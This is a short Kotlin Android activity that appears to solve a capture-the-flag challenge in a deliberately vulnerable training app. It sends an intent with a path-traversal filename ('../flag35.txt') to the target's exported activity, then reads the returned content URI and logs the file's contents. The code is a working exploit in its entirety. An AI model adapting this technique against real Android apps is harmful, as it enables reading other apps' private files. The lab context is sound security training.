package com.example.gghhj

import android.annotation.SuppressLint
import android.app.Activity
import android.content.Intent
import android.os.Bundle
import android.util.Log
import androidx.annotation.Nullable
import java.io.BufferedReader
import java.io.IOException
import java.io.InputStreamReader


class Flag35: Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val intent = Intent()
        intent.putExtra("filename", "../flag35.txt")
        intent.setClassName(
            "io.hextree.attacksurface",
            "io.hextree.attacksurface.activities.Flag35Activity"
        )
        startActivityForResult(intent, 42)
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, @SuppressLint("KotlinNullnessAnnotation") @Nullable data: Intent) {
        Log.i("Data", "Uri: " + data.getData())
        try {

            val inputStream = getContentResolver().openInputStream(data.getData()!!)
            val reader = BufferedReader(InputStreamReader(inputStream))
            var line: String?
            while ((reader.readLine().also { line = it }) != null) {
                Log.d("Kero", " [*] " + line)
            }
        } catch (e: IOException) {
        }
        super.onActivityResult(requestCode, resultCode, data)
    }
}